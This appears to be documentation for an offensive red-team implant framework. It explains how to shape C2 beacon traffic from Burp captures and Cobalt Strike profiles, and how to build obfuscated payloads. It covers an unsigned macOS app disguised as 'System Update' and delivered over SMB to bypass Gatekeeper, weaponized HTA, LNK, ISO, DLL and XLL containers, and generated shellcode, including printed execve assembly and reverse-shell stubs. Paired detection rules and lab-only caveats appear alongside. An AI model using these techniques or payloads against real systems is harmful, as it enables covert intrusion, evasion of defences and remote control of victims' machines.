**Import from Burp.** The builder's Network/C2 section has an **Import from Burp** box: paste a raw HTTP **request** (Burp → proxy history → *Copy*) and `POST /api/evasion/burp2profile` (`evasion.NetworkFromBurp`) maps it into the malleable knobs — request-line + `Host` → `poll_url` (+ `tls_mimic_sni`), `User-Agent` → `user_agent` (+ an inferred `tls_hello` so the JA3/JA4 stays coherent with the advertised browser), and the remaining headers → `headers` (hop-by-hop/identity headers dropped). So the beacon blends with real traffic you captured on the engagement. Honest limits: there is **no method/body field** (the rascal chooses its own verbs — a POST body is not represented), the query string is stripped from `poll_url` (request-time state, not identity), and only the request half of a request/response pair is read. It **imports HTTP identity, not TLS internals** — `tls_hello` is *inferred from the UA*, so verify it against the capture's real ClientHello.

**And the limit that bites, because this is the most likely route to a bad profile:** a real capture carries real **secrets and session state** — its `Authorization` token, its `Cookie`, its per-request `client-request-id`. All three are genuine, and from the moment they are pasted they are **constants**, so every beacon built from that profile sends them forever. They are imported **verbatim and flagged**, never silently dropped (discarding a header the operator can see in their own capture is its own kind of lie): `NetworkFromBurp` runs the linter and surfaces its `headers` findings as import notes, plus a dedicated note for `Cookie` — which the linter cannot judge by shape, since `s=1` looks like nothing and is just as stale. The notes render as **`⚠` warnings in their own block**, in the same `var(--warning)` the lint panel uses; a clean browser capture still shows a plain `✓` and no warning block at all. Replace a per-request value with `{{uuid}}` / `{{hex:N}}` and delete the rest.

**The import MERGES headers** (imported keys win, previously set ones persist — deliberate, so a header set can be assembled from two captures), and there is **no replace option**. The consequence is worth knowing: importing a *clean* capture after a dirty one shows a plain `✓`, because the notes describe that import — while the earlier capture's token is still in the profile. The standing **Malleable Lint** panel is what covers this, since `Lint()` is evaluated against the whole profile; the **Profile Editor** (`✎`) is the only place the full merged header set is visible at once. For the same reason the captured-`Cookie` rule lives in `Lint()` rather than in the importer: `session=ab12cd34` is too short for the opaque-key heuristic, so without its own rule it would have been mentioned exactly once and never again.

The web UI exposes all of this as the **Evasion Profile Builder** (`/evasion`), which renders validation + the honest rest-gaps + the generated `kitgen` command. See [Web UI](Web-UI.md).

### Malleable C2 import / export (Builder section **Malleable C2** → `⇄ Editor`)

The Builder's profile is a **struct** (`NetworkConfig`: user agent, uTLS ClientHello family,
headers, poll URL, rotating endpoints, SNI, timing fence). A Cobalt Strike malleable profile is
a **language**. They overlap only partly, so this is a translator that **names what it cannot
carry** rather than a compatibility claim — the report pane is the feature.

**Where it lives.** It is a **form section of its own**, `Malleable C2`, sitting between
`Network / C2 Shaping` and `Delivery` and built exactly like `Loader Hardening` — same accent
stripe, same chevron, same collapse, same "n set" pill, all of it from `initCollapsibles()`
rather than bespoke layout code. The section holds one button, **`⇄ Editor`**, and the editor
(toolbar, profile text, report, status line) opens **inside** the section, stacked vertically to
fit the form column. The header link `⇄ Malleable C2` still works and now un-collapses the
section, reveals the panel and scrolls to it.

> It was previously a *modal*, and a broken one: the markup carried six class names
> (`.ed-overlay`, `.ed-win`, `.ed-foot`, `.ed-actions`, `.ed-sub`, `.ghost`) that are defined
> **nowhere** in the page, so it rendered `position:static` and full-bleed, permanently visible
> in the middle of the form, and `openMalleable()`'s `show` class styled nothing either. No test
> and no live check caught it, because all of them asserted DOM content and API values rather
> than rendering. A guard now fails on any class used in that markup but missing from the page's
> `<style>` blocks.

**What maps cleanly**

| malleable directive | → |
|---|---|
| `set useragent` | `network.user_agent` |
| `http-get` → `client` → `header "X" "Y"` | `network.headers` |
| `http-get set uri "/a /b /c"` | `network.endpoints` — both are rotation sets |
| `https-certificate set CN` | `network.tls_mimic_sni` |
| `set sleeptime` + `set jitter` | `poll_min_ms` / `poll_max_ms` |

Two of those are **lossy and say so in the report**: Cobalt Strike jitters **downward** from
`sleeptime`, so `30000 ±40%` becomes the fence `[18000, 30000]`; and `poll_url` is an
**inference** from the certificate CN plus the first URI, because a malleable profile carries
no host at all.

**What cannot be represented — reported by name, never dropped**

The transform blocks are the heart of a malleable profile and have no equivalent here:

```
metadata { base64url; prepend "xoxb-"; header "Authorization"; }
```

means *base64url the session metadata, prefix it, and put it in the Authorization header*. This
transport has its own framing and **no placement language**, so every `metadata`/`id`/`output`
block comes back in the report with that reason and its full content, so an operator can see
what they would have to rebuild by hand. Same for `server { … }`: in Cobalt Strike the team
server shapes its responses from the profile, while here the C2 **is this console**. And
`http-post set uri` is deliberately *not* folded into `endpoints` — a GET to a POST-only path is
a conspicuous 405.

Directives that describe a **Beacon** rather than a network identity (`spawnto`,
`process-inject`, `stage`, `pipename`, …) are listed separately as **internals**: they are not
gaps in the translator.

**Import touches only the `network` section.** Telemetry, environmental keying, runtime and
loader settings have no counterpart in the language, and overwriting them from an import would
destroy choices a malleable profile never mentions. The report says so.

**Export** writes the identity layer back as profile text, with a header naming what it does
**not** carry: the transform blocks (so the result is *not* a working Cobalt Strike profile
until you add them), the uTLS ClientHello family (the language cannot express a JA3/JA4 mimic
at all), and this transport's gatekeeper / long-poll / obfuscation / cover-site behaviour.

Verified against eight real community-style profiles (Slack, Amazon CDN, Google APIs, OneDrive,
jQuery CDN, GitHub API, Outlook/O365, Cloudflare Workers) — all eight parse. Example, live:
`7 directives mapped, 10 could not be represented, 1 are Beacon internals`. Backed by
`POST /api/evasion/malleable/import` and `/export`.

### Live build pipeline ("Execute")

> **Running the Builder from a container.** The console is often not on the machine that has the repo. kitgen is a
> single static binary that carries its own Go toolchain, so putting it on the image's `PATH` is enough to make
> Execute build for real — no repo, no network, no host Go. The full-live demo does exactly that
> (`KITGEN=1`, ~100 MB, the first build downloads the toolchain once) and its `builder_stage` proves the whole
> chain: POST → SSE → artifact → **a 31 MB rascal that joins the mesh in 30s, answers the operator's signed
> commands and reports the capset the card asked for**. Paste your own signing pubkey into **Signing key** or the
> Builder mints a throwaway one and the result is a rascal nobody in your engagement can command.
>
> **Cross-building kitgen itself:** `make kitgen HOST_OS=linux HOST_ARCH=arm64`. The embedded toolchain must match
> the kitgen binary's platform, and the archive's filename does not record which platform it is for — so the
> Makefile caches one tarball per platform and writes `kitgen/assets/toolchain.platform`, which kitgen enforces at
> startup. Before that stamp existed, cross-building on a Mac silently embedded a **darwin** compiler into a Linux
> binary and the symptom only appeared later as an exec-format error from the compiler.

Beyond the copy-paste command string, the Builder can **build the payload live** and stream the pipeline. The **Build pipeline** block renders the ordered kitgen stages — `kitgen` (resolve/build the builder) → `toolchain` (embedded Go) → `workspace` (source extract) → `permute` (per-build permutation, +junk-code) → `compile` (`go build`/`garble`) → `corecfg` (rust only: kitgen stamps the core's config blob) → `nim-wrap` (windows/amd64 nim-loader only) → `mutate` (metadata clean) → `app-bundle` (darwin only) → `package` — as a stepper. Pre-Execute the states are derived client-side from the current config (`skipped(reason)` for stages a mode/OS/flag turns off, honestly labelled); **Execute** then drives them live over Server-Sent Events (`/api/evasion/build/stream`), turning each row `running`→`done`/`failed` and appending the real build log. On success a **Download** button serves the artifact (`/api/evasion/build/artifact`).

The engine is **parametrizable** via a strategy selector (advisory OPSEC hints, never refusals):

| Strategy | What it does | Requirements / OPSEC |
|----------|--------------|----------------------|
| `host-kitgen` *(default)* | Resolve a `kitgen` on `PATH`, else build `./kitgen/` from source once, then `kitgen generate`. Fully self-contained (kitgen carries its own embedded Go toolchain). | None — no network, no daemon. Recommended. **Needs one of the two:** a `kitgen` on `PATH`, or the repo (a `go.mod` above the working directory) plus `go`. With neither, Execute ends at `kitgen not on PATH and repo root not found` — which is what happened in every containerised console until the demo started baking kitgen into its operator image. |
| `raw-host` | Direct host `go build` / `garble build` of the rascal (or stub), baking key + profile via `-ldflags`. | The kitgen-only stages (permute/junk/mutate) are honestly **skipped**; nim-loader not supported here. |
| `docker` | Containerized build via `build/Dockerfile.kitgen` (pinned go + garble + zig), run with `--network none`. | Needs a Docker daemon (`$DOCKER`); nim-loader not supported. Never joins the `raccoon-mesh` network. |
| `release-download` | Download a prebuilt `kitgen-<os>-<arch>` from the GitHub Release, **verify against `checksums.txt`**, cache it, then run like `host-kitgen`. | **Reaches out to GitHub from the operator host — an OPSEC deanon risk.** No silent fallback if unreachable. |

All strategies support all deployment modes (`stageless`/`staged`/`nim-loader`); `shellcode` remains a documented rest-gap and is surfaced as a `failed` compile stage with the honest reason. Mode/OS-specific stages that don't apply show as `skipped(reason)`, not errors.

**OPSEC.** The built binary is a deliberate operator-side artifact (kitgen's whole purpose); the intermediate workspace is transient and swept on a TTL. **Secrets never leave the host safely:** the staged-mode PSK is read from the controller's own `$MESH_PSK` env and passed via `cmd.Env` — never the request body, never argv, never the log. When no signing key is supplied a fresh Ed25519 keypair is generated in-process and only the **public** half goes to `kitgen --key`; the **private** half is delivered to the operator's own loopback browser as a one-time `keypair` event (mirroring kitgen printing it to the terminal) and is never logged or audited. A defensive redactor masks any stray "Private Key" line in the stream. The audit entry records `strategy`/`os`/`arch`/`mode` only.

## macOS `.app` bundle + SMB Gatekeeper delivery (mac-10)

An **unsigned** `.app` that reaches a default Mac **without** the `com.apple.quarantine` xattr launches **without** the first-launch Gatekeeper prompt (T1204.002 + T1553.001). Files arriving over a *mounted SMB share* (or an internal copy) don't get quarantined the way browser/Mail downloads do — so kitgen ships the two halves plus a verifier:

- **Packaging** — `kitgen generate --os darwin --arch arm64 --key <pub> --app-bundle [--app-name "System Update" --bundle-id com.apple.softwareupdate --app-agent]` writes `<AppName>.app` next to the raw rascal (`pkg/appbundle`: `Contents/{MacOS/<exec>, Info.plist, PkgInfo, Resources/}`). It prints an **UNSIGNED** warning and a default-`CFBundleIdentifier` warning. `pkg/mutate` still disclaims Mach-O — the bundle is a separate post-build step, and **signing/notarization is a documented rest-gap**.
- **Delivery** — `kitgen smb-serve <dir> [--addr host:port]` serves a directory over a minimal **read-only SMB 2.0.2 guest** share (`pkg/smbserve`). Default `0.0.0.0:4455`; real macOS `smbfs` expects `445` (needs root). **Rest-gap:** the wire encoding is unit-tested against an in-process client only — it is **NOT interop-verified against a real smbfs/Finder client**, is SMB 2.0.2-only/guest-only/read-only, and won't complete against clients that require SMB 3.x, encryption, or enforced signing. "Mount → copy → double-click" stays an authorized-lab task.
- **Verify on-target** — the `gatekeeper <path> [clear] [json]` peer command reads (and optionally strips) `com.apple.quarantine`, giving an honest launch assessment. Off darwin it reports `Supported=false` rather than a misleading verdict. `clear` is active-evasion, lab-only. See [Command Reference](Command-Reference.md).

Paired detection: `detection/sigma/macos_smb_app_bundle_execution.yml` (SMB mount + exec-from-`/Volumes/…app/Contents/MacOS/` + `xattr -d com.apple.quarantine`; honest note that `smbserve` is server-side and emits nothing on the victim). Authorized-lab use only.

## The output-container matrix — what can carry what

Two axes get conflated whenever output formats are listed together, and the
confusion costs engagement steps:

- **Byte renderings** — `bin`, `base64`, `c`, `ruby`, `python`, `powershell`,
  `csharp`, `hex`. `pkg/shellcode` produces these, with Fritter's own numbering
  so `-f 7` means the same thing in both tools. They are *text*, not containers.
- **Containers** — a file a target platform will load and run. That is this
  table.

`pkg/scfit` holds the matrix as code, and it is the single source of truth: the
build refuses a mismatch from it, the UI renders it, and the table below is
generated from it. A matrix that lives only in a document drifts from the one
the build enforces, and the document is what people read.

| container | runs on | takes | how the payload gets control | implemented in | verification |
|---|---|---|---|---|---|
| `dll` | windows/amd64 | shellcode | DllRegisterServer (regsvr32) plus a rundll32-style Start export | `loader/sc (Nim) via the scload build stage` | executed |
| `xll` | windows/amd64 | shellcode | xlAutoOpen, called by Excel after the add-in loads | `loader/sc (Nim) via the scload build stage` | compiled, not executed |
| `cpl` | windows/amd64 | shellcode | CPlApplet, called by control.exe / Control_RunDLL | `loader/sc (Nim) via the scload build stage` | executed |
| `exe` | windows/amd64 | shellcode | main(), detonating immediately | `loader/sc (Nim) via the scload build stage` | executed |
| `dylib` | darwin/arm64 | shellcode | __attribute__((constructor)), which runs before main of the host process | `pkg/scwrap` | executed |
| `macho-exe` | darwin/arm64 | shellcode | main(), mapping the payload MAP_JIT and jumping to it | `pkg/scwrap` | executed |
| `so` | linux/arm64 | shellcode | __attribute__((constructor)) | `pkg/scwrap` | executed |
| `elf-exe` | linux/arm64 | shellcode | main(), mapping the payload and jumping to it | `pkg/scwrap` | executed |
| `hta` | windows | command | mshta.exe runs the embedded script on open | `pkg/htaweapon` | executed |
| `lnk` | windows | command | Explorer resolves the shortcut when the user clicks it | `pkg/lnkweapon` | generated, not compiled or executed |
| `iso` | windows | files | The user mounts it; Explorer shows the contents | `pkg/isoweapon` | generated, not compiled or executed |
| `vhd` | windows | files | Explorer attaches it on double-click | `pkg/vhdweapon` | generated, not compiled or executed |
| `app` | darwin | executable | LaunchServices runs CFBundleExecutable | `pkg/appbundle` | compiled, not executed |
| `msi` | windows | files | msiexec runs the install sequence, including custom actions | **—** | needs an external tool that is not installed here |

The **verification** column is `pkg/scfit`'s `Tier` for that row, read back from the
code rather than remembered: `dll`, `cpl`, `exe` and `hta` had stood at *compiled* /
*generated* here long after Windows Server 2019 actually ran them — the three
loader formats with CPU figures in the payload thread, the HTA with mshta writing
its marker (`pkg/scfit/scfit.go`; [Verification Status](Verification-Status.md)).
`xll` is still *compiled, not executed* on purpose — its export detonates and
**Excel's own loading path has never been exercised**, because the lab host has no
Office.

### `loader/sc`'s injection techniques, and the flags that pick one

The container decides *who* loads the artefact; the **technique** decides how the
payload starts running inside it. `loader/sc/build.sh --technique <name>` selects
one at compile time, and only the chosen branch compiles —
`controller/buildengine.go` gates the same list for the web Builder's injection
dropdown. There are **seven**. The per-technique table, with what each one costs
and what it was measured to do, is [`loader/sc/README.md`](../../loader/sc/README.md);
that file and the five inventories `controller/sctechnique_parity_test.go` holds in
agreement are the authority, and the names are deliberately **not** re-listed on
this page — a sixth copy in prose is one no test reads, and a technique list that
undercounts itself is how an entry goes missing from an accept-list.

Two flags belong to one technique each:

- **`--proxy-load` / `--proxy-callback <module!func>`** — `pool_direct` only, and
  a no-op warned about with any other technique. The fully parametrizable version
  of that surface is the `proxyload` armory BOF ([BOFs](BOFs.md)).
- **`--callback-wait-ms N`** — `callback_enum` only. It bounds how long `run()`
  waits on the enumeration thread instead of the `INFINITE` that `local_mapping`
  and `pool_direct` use, so in a library format the host application stalls for at
  most *N* ms. **In the `exe` format that same bound is not a stall but the
  payload's maximum lifetime**: an EXE's whole lifetime *is* `run()` returning, so
  the process exits when the wait expires and takes the payload with it — while the
  same payload in the same format under `local_mapping`/`pool_direct` waits
  `INFINITE` and lives indefinitely. `0` detaches, which is meaningful for
  `dll`/`xll`/`cpl` — the host keeps the process alive after `run()` returns — and
  in the **`exe`** format means **the payload will not run at all**, because the
  process exits before kernel32 has called it. `build.sh` warns on both of those
  `exe` cases and **refuses** a wait that is not digits-only within
  `0..4294967295` (the number reaches `WaitForSingleObject`'s uint32, where `-1`
  would wrap to the `INFINITE` this technique was specified not to use), and
  `inject.nim` is the single authority for the default.

**`callback_enum` is the one technique that has never been detonated, and it
carries two tiers rather than one.** The payload's address goes to
`kernel32!EnumUILanguagesW` as its enumeration callback, so the OS makes the call
and nothing in the loader transfers control into the executable region. The
artefact is **compile-/export-/import-verified** and has **not been detonated**;
and the *frame above the payload belonging to kernel32 localisation code* — the
only reason to prefer it over `local_mapping` — is **UNMEASURED**, because no
native x64 host **with a stack-walk trail** is available here. Both tiers are in
the Builder's own option label rather than a tooltip. The callback also fires
**once per installed UI language** while the payload keeps returning TRUE, which
the loader documents rather than defends: a run-once guard would be our code
deciding whether to call the payload, which is the direct call site the technique
exists to remove. Paired detection, both halves:
[`detection/yara/office_addin_loader.yar`](../../detection/yara/office_addin_loader.yar)'s
`loader_sc_callback_enum_technique` for the artefact, and
[`detection/sigma/callback_enum_kernel32_callback_windows.yml`](../../detection/sigma/callback_enum_kernel32_callback_windows.yml)
for the behaviour — written from `inject.nim` and **never fired**, since the
ETW-TI-capable detonation that would fire it is the same one that would measure
the kernel32 frame. Both rules' tiers are in
[`detection/README.md`](../../detection/README.md).

### What it refuses, and why that is new

`loader/sc` validated the format name and the technique name and **nothing
else** — `build.sh` checked only that the `--embed` file existed. So handing it a
darwin/arm64 payload and asking for a Windows XLL **built successfully** and
produced an artefact that could only crash on the target. That was survivable
while every payload in the tree was Windows-oriented; `pkg/scgen` generating
darwin/arm64 bytes turned it into a trap.

`scfit.Fit` now answers in words an operator can act on:

```
xll   + darwin/arm64  → refused: "xll runs on windows; the payload is darwin/arm64.
                         A darwin/arm64 payload cannot execute in a windows process
                         no matter how it is wrapped."
dll   + windows/386   → refused: "dll is windows/amd64; the payload is windows/386.
                         The instruction encodings are not interchangeable."
app   + any shellcode → refused: "app takes executable, not shellcode."
msi   + any           → refused: "msi is not implemented in this tree."
xll   + undeclared    → ALLOWED, with a warning naming what will happen.
```

An undeclared platform is allowed on purpose. Refusing it would block every BYO
payload whose provenance only the operator knows; accepting it silently would be
worse than either.

And a payload this tree **recognises** overrides a wrong declaration.
`scfit.Detect` knows `pkg/scgen`'s own stubs by the same anchor the paired YARA
rule uses, and it also catches the common mistake of passing a *file* where raw
bytes were expected:

> this is a 64-bit Mach-O FILE, not raw shellcode — it has a header and load
> commands, and jumping to offset 0 would execute the header

`Detect` deliberately does **not** classify arbitrary bytes. Shellcode has no
header, and a heuristic that guesses wrong is worse than none because it would
override a correct declaration.

### `pkg/scwrap` — the four native containers

A dylib or Mach-O executable on macOS, a shared object or ELF executable on
Linux. All four were **executed**, not inspected:

| container | how it was run | result |
|---|---|---|
| Mach-O executable | run directly on an Apple Silicon host | exit **11**, marker file written |
| dylib | `DYLD_INSERT_LIBRARIES` into a locally built unsigned host | exit **13**, marker file written |
| ELF executable | `debian:bookworm-slim`, `--platform linux/arm64` | exit **21**, marker file written |
| shared object | `LD_PRELOAD=… /bin/true` in the same container | exit **23**, marker file written |

Reproducible: `RD_SCWRAP_EXEC=1 go test ./pkg/scwrap/` for the macOS pair and
`RD_SCWRAP_EXEC_LINUX=1` for the Linux pair, which additionally needs docker.
Both gates skip with a reason rather than passing quietly.

The containers are compiled from **generated C**, which is returned in the result
so it can be read instead of trusted. Emitting a valid Mach-O dylib or ELF shared
object by hand means load commands, segments, a symbol table and a correct
`__mod_init_func` — a large amount of code whose only job is to be accepted by
the system loader, which a compiler already does correctly. The cost is that a C
compiler is needed on the build host, and when it is missing the error names the
one it looked for.

### Windows: the EXE format in the existing Nim loader

`loader/sc` already had `detonate()` and three export wrappers around it. The
fourth format is a standalone executable, and it was the cheapest addition on
this page — with one measured trap:

`nim c --app:gui` on a macOS host runs Nim's **Mac app-bundle** path even when
cross-compiling to Windows. It printed *"Created Mac app bundle: loader.app"*,
**ignored `-o` entirely**, and exited **0**. The build reported success and
produced no `.exe`. The fix is `--app:console` plus
`--passL:-Wl,--subsystem,windows`, which mingw honours and Nim does not
reinterpret.

The export check does not apply to an EXE — it exports nothing — so what is
verified instead is that the PE characteristics say *executable image* and not
*DLL*. Without that, an `--app:lib` slip would produce a `.exe` Windows refuses
to run, and the only symptom on the target would be silence.

Result: `PE32+ executable (GUI) x86-64`, 115 200 bytes, no DLL characteristic.
The other three formats were rebuilt afterwards and still export
`DllRegisterServer`, `xlAutoOpen` and `CPlApplet`.

### HTA and MSI: the two that are not what the list implies

**An HTA cannot carry shellcode.** `mshta.exe` runs script; there is no way to
hand raw bytes an instruction pointer from inside it without reaching through
something else. An HTA belongs on the same axis as a LNK — it carries a
*command*, and the command fetches or starts the thing that actually runs. Listing
HTA beside XLL and DLL conflates a launcher with a loader.

What `pkg/htaweapon` does produce is a correct HTA with `HTA:APPLICATION` (without
which the script runs in the Internet zone and `ActiveXObject` is blocked —
a failure that looks identical to being detected), JScript or VBScript, and
escaping that is tested against hostile commands. `"Hidden"` hides a *window*,
not the `mshta.exe` process.

**No MSI is produced.** A Windows Installer package is an OLE compound document
carrying the Installer table schema, and none of `wixl`, `msibuild`, `msiinfo` or
`gcab` is installed on this host. `WiXSource()` emits WiX source — including the
`Execute="deferred" Impersonate="no"` custom action that is the entire offensive
interest in an MSI, and the loudest line in an `msiexec` log — plus the command
to compile it elsewhere. The generated file says *"THIS IS WiX SOURCE, NOT AN
MSI"* in its own header, and the function is called `WiXSource` for the same
reason.

### Paired detection for the containers

**`detection/yara/scwrap_native_containers.yar`.** The containers are compiled,
so their instruction bytes vary with the compiler — anchoring on code would be
anchoring on clang. What does not vary is the API sequence needed to get
executable memory, and on macOS `pthread_jit_write_protect_np` is rare enough to
discriminate. Measured: **0 false positives across 973 system Mach-O files** and
**0 across 677 files in a slim Debian container**.

That second number was *better* than predicted — the comment originally expected
the Linux rules to flood — so the rule now records both the number and the
caveat: that corpus is narrow, the size bounds are doing most of the work, and
padding a file defeats them.

**`detection/sigma/linux_shellcode_container_exec.yml`** is the arm that survives
recompilation: an anonymous mapping becoming executable, then a pid whose
executable image is replaced *without a fork*, plus `LD_PRELOAD` pointing at a
path no package manager writes to. Without eBPF or auditd rules on `mprotect`,
the first arm is invisible and the rule degrades to "something exec'd a shell" —
which it says.

**`detection/sigma/windows_mshta_hta_launcher.yml`** keys on the process chain
`mshta.exe → cmd.exe → something`, on `mshta` with an `http(s)` or UNC argument,
and on an HTA under a user-writable path. It states plainly that nothing was
executed on a Windows host, and that AMSI — which sees the script content and is
not obfuscated against — is probably the better detection in most environments.

## `pkg/scgen` — generating shellcode, not just wrapping it

Everything else on this page takes shellcode as INPUT. `pkg/shellcode` formats it
and keys it to a target, `pkg/packer` binds it to a launcher, `pkg/fritter` drives
a mutator over it. None of them produce any — the Evasion Builder's shellcode mode
is called BYO for that reason. `pkg/scgen` is the missing half.

### What exists, and how far it has been taken

| target | payloads | verification |
|---|---|---|
| `darwin/arm64` | `exec`, `reverse-tcp` | **executed** — `exec`: the stub exec'd `/bin/sh -c`, the exit code came back through a harness and the marker file appeared on disk. `reverse-tcp`: a real listener accepted the connection, a command went down the socket and its output came back — and with no listener the payload exits 1 without spawning a shell |
| `linux/amd64` | `exec`, `reverse-tcp` | **executed** — `exec`: on a Debian 12 x86_64 VM, the stub exec'd `/bin/sh -c` from an ELF and from an `LD_PRELOAD` `.so`; the generated wrapper was also built natively there with gcc 12.2 and re-run. `reverse-tcp`: all 125 bytes match clang's assembler and returned a shell over a real socket — but under **QEMU user emulation** in an amd64 container on an arm64 host, not a native kernel |
| `linux/arm64` | `exec`, `reverse-tcp` | **executed** — in a native `debian:bookworm-slim` `--platform linux/arm64` container: `exec` returned exit 21 and wrote the marker; `reverse-tcp` delivered a shell answering `id` with `uid=0` |

Every `Target` carries its verification tier verbatim in `Targets()`, and every `Spec` missing `Payload` defaults to `exec`. That table is deliberately three rows: a catalogue listing targets whose stubs are "planned" is what makes a generator untrustworthy, because every entry then has to be checked before use.

### Why Windows is not in that table

Linux and macOS reach the kernel through numbered syscalls that are stable and
documented, so a working stub is a dozen instructions. Windows has no stable
syscall numbers: a payload must walk the PEB to kernel32 and resolve
`LoadLibrary`/`GetProcAddress` by hash, or carry per-build ntdll stubs. That is a
different and much larger job — and it could not be executed even once from the
host this was written on, so a hand-written Windows stub here would ship with
"disassembled and plausible" as its only credential.

Windows is therefore served the same way `pkg/fritter` serves mutation: by
DRIVING an external tool (`msfvenom`, `donut`) through `exec.LookPath`, and by
the Bandit PIC blob this framework already builds and tests.

### The bytes are computed, not pasted

`pkg/scgen/arm64.go` is a minimal AArch64 encoder — `adr`, `sub sp`, `stp`,
`mov`, `svc`, and nothing else. Each function was checked against the bytes
**Apple's own assembler** emits for the same mnemonic, and those twelve
comparisons are known-answer tests. The complete 66-byte payload for the command
`id` is asserted byte-for-byte against an assembled reference.

Checking an encoder against the same field tables it was written from proves
nothing, which is why the reference comes from a different tool.

### The exec payload (darwin/arm64)

Thirteen instructions that build an argv on the stack and call
`execve("/bin/sh", {"/bin/sh", "-c", CMD, NULL}, NULL)`. Every pointer is formed
with `ADR`, so there is no absolute address and no relocation: the bytes run
wherever they are mapped. (Linux poses the same job in the amd64/arm64 encodings with their own syscall numbers and trap instructions; the payloads are separate stubs, not flags on one.)

```
adr  x0, +52            ; x0 = "/bin/sh"
adr  x3, +60            ; x3 = "-c"
adr  x4, +63            ; x4 = the command
sub  sp, sp, #32        ; room for a 4-entry argv
stp  x0, x3, [sp]       ; argv[0] = path, argv[1] = "-c"
stp  x4, xzr, [sp,#16]  ; argv[2] = cmd,  argv[3] = NULL
mov  x1, sp             ; x1 = argv
mov  x2, #0             ; x2 = envp = NULL
mov  x16, #59           ; SYS_execve
svc  #0x80
mov  x0, #1             ; only reached if execve failed
mov  x16, #1            ; SYS_exit
svc  #0x80
```

A shell is used rather than a direct exec because running an arbitrary command
means parsing it into argv, and a stub doing its own word-splitting would
disagree with the operator's shell about quoting in ways nobody discovers until
it matters.

### The reverse-tcp payload

A separate stub per target: `socket` → `connect` → `dup`/`dup3` all three standard
descriptors onto the socket → `execve("/bin/sh", {"/bin/sh", NULL}, NULL)`.
`LHost` must be a literal IPv4 address (the stub embeds four bytes of `sockaddr_in`
and has no resolver; a hostname is refused rather than resolved at generate time),
and `connect`'s return value is checked: with nothing listening the payload
exits 1 **without** spawning a shell. The code block is bit-identical for every
listener — only the trailing 16-byte `sockaddr_in` changes — which is what makes
the paired YARA rules robust across infrastructure. arm64 Linux uses `dup3`
(no `dup2` in the generic table) with flags `0`; a stray `O_CLOEXEC` would close the
shell's stdio at exec.

### Rest-gaps, which travel with every generated payload

Every `Result.RestGaps` names what that stub does *not* do; the shared core:

- **It spawns a shell.** `/bin/sh -c` (exec) or a fresh `/bin/sh` with stdio on a
  socket (reverse-tcp) puts the entire behaviour in front of process-creation and
  egress telemetry. This is a payload for getting code running, not for staying
  unnoticed.
- **No NULL-free form.** Embedded strings are NUL-terminated, MOV immediates carry
  zero bytes, and `sockaddr_in` contains zeros by construction. Bad bytes are
  REPORTED with their offsets; nothing is rewritten, because avoiding a byte needs
  an encoder with a decoder stub and there is none here.
- **No fork.** `execve` replaces the calling process, so a loader does not survive
  to clean up or report back.
- **No cover for the other architectures.** Only the three targets above exist:
  `darwin/amd64` needs the `0x2000000` syscall class bit and a different encoding;
  Windows has no stable syscall numbers (see above); reverse-tcp is **IPv4 only**
  (`AF_INET6` would need a 28-byte `sockaddr_in6` and a different socket family).
  None is quietly substituted.
- **reverse-tcp extras:** one `connect`, **no retry/sleep/jitter** — listener down
  at connect time means exit 1; **cleartext**, no TLS or listener authentication;
  the **listener address is in the bytes** (recovering the artifact recovers the
  infrastructure).
- **No anti-analysis.** `"/bin/sh"` sits in the bytes as plain ASCII — which is
  exactly what the paired YARA rules anchor on.

### The paired detection, and what it is worth

Three YARA arms, because byte rules are fragile by nature:

- **`detection/yara/scgen_darwin_arm64_exec.yar`** anchors on the 40 fixed code
  bytes — the stack-built argv immediately followed by the execve trap. Measured:
  **0 hits across /bin and /usr/bin (964 files)**, and it **MISSES the payload
  after a single four-bit register change**. `pkg/fritter` exists to make that
  change. A signature on generated bytes is a tripwire for the lazy case.
- **`detection/yara/scgen_darwin_arm64_revtcp.yar`** keys on the bit-identical
  132-byte code block (not the mutable `sockaddr_in`), so it catches the payload
  whatever IP/port it dials.
- **`detection/yara/scgen_linux_revtcp.yar`** carries **two** rules — one per
  architecture — because Linux syscall numbers and instruction sets are unrelated
  (`socket` 41 amd64 vs 198 arm64; `dup2` vs `dup3`; `syscall` vs `svc #0`). Each
  anchors on a bit-identical code block (125 B amd64, 144 B arm64).

Both reverse-tcp rules still miss any change to the instruction stream — a
different register, a reordered dup sequence, or an encoder in front defeats them.
The behavioural Sigma arm (`detection/sigma/macos_shellcode_shell_exec.yml`, plus
the Linux shell rules) is what survives mutation.

**`detection/sigma/macos_shellcode_shell_exec.yml`** is the arm that survives
mutation, because it keys on what `execve` does rather than on how the stub is
encoded: a pid whose executable image is REPLACED without a fork, running
`/bin/sh -c`, from code that lives in anonymous executable memory. It needs
EndpointSecurity-class telemetry to be more than a hunt filter, and it says so.
One prediction in that rule is explicitly UNMEASURED: the broad hunt companion
was expected to false-positive on libc's own execve stub and did not, because on
current macOS libc lives in the dyld shared cache rather than in those files. Its
false-positive rate against real libc code is unknown, not low.

### Reproducing the "executed" claim

```
RD_SCGEN_EXEC=1 go test -run ActuallyRuns ./pkg/scgen/
```

Gated, because it executes generated shellcode: the in-tree harness runs only when
asked (`RD_SCGEN_EXEC=1`), only on `darwin/arm64`, and only if `clang` is present.
Everywhere else it SKIPS and says why, rather than passing quietly and making the
"executed" tier look verified on a machine that never ran it. The `linux/amd64` and
`linux/arm64` executed tiers in `Targets()` were taken on the VMs/containers named
in each target's `Note` (Debian 12 x86_64; native arm64 `debian:bookworm-slim`;
amd64 reverse-tcp additionally under QEMU user emulation, not a native kernel).

Both falsifications were checked: a wrong syscall number makes the harness exit 1
(the stub's own failure path), and a wrong argv offset makes the shell exit 127.

## Validating the paired detection rules

Every technique above ships a Sigma/YARA rule under `detection/`. Structurally validate the whole set with:

```
kitgen detect validate [--dir detection] [--json]
```

Pure-Go (no libyara / sigma-cli): it enforces the Sigma required schema (title/id/logsource/detection+condition), unique UUID ids, and this repo's convention fields (author/date/level/tags/references/status/description/falsepositives), and lints YARA rule blocks (rule declarations, balanced braces, a `condition:` per rule, duplicate names). Warnings flag convention drift; only real schema/lint errors set a non-zero exit (CI-friendly). **Honest scope:** it does NOT compile rules against a Sigma or YARA backend — run `yara` / `sigma convert` before trusting backend semantics.

## Engagements & reporting

- `kitgen engagement new <name> [--scope a,b,c]` — isolated engagement (keys/armory/audit/notes). `--scope` is a host/CIDR **ROE allowlist**; empty scope means deploy is **default-deny**. `use`/`list`/`show`/`close` manage them; `close` prints the honest manual follow-ups it can't perform offline.
